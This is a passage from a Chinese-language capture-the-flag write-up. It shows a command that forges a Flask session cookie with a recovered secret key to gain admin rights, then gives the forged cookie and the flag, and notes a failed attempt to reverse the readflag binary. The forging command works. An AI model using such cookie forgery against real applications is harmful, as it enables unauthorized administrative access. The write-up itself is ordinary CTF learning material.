python flask_session_cookie_manager3.py encode -s 'Rm7GbQJ4uDikyiis6miD7YwsN11rEjfL' -t "{'admin':True}"
```

最后得到伪造的session所对应的cookie为：`eyJhZG1pbiI6dHJ1ZX0.ZgBMeg.t2OWSLBvEeZpMPUZNBFFcmsFS-o`，手动填入浏览器中，并访问/flag

![4ac0b231a81aeef5ed48fde37b6f6650](./images/06.webp)

最后得到flag：`kalmar{Rem3Mbr_T0_fl0sh!}`

查看Wells的丢人过程

我想着不是伪造出session最后的结果时运行`/readflag`这个可执行文件，便尝试读取了一下，转化为二进制，再发给逆向的同学看看能不能找出flag**位于哪里命名为什么**直接读取出来

也确实逆向出来，找到了flag的位置以及名称

![3e0b6376b99ca459bfbfb08201947ec8](https://wells.host/3e0b6376b99ca459bfbfb08201947ec8.png)

但出题人也估计想到了这一点，位于`flag.txt`设置了权限，没法被直接读取出来。。。。。。。

**跪谢逆向的同学：L0SJ0K**
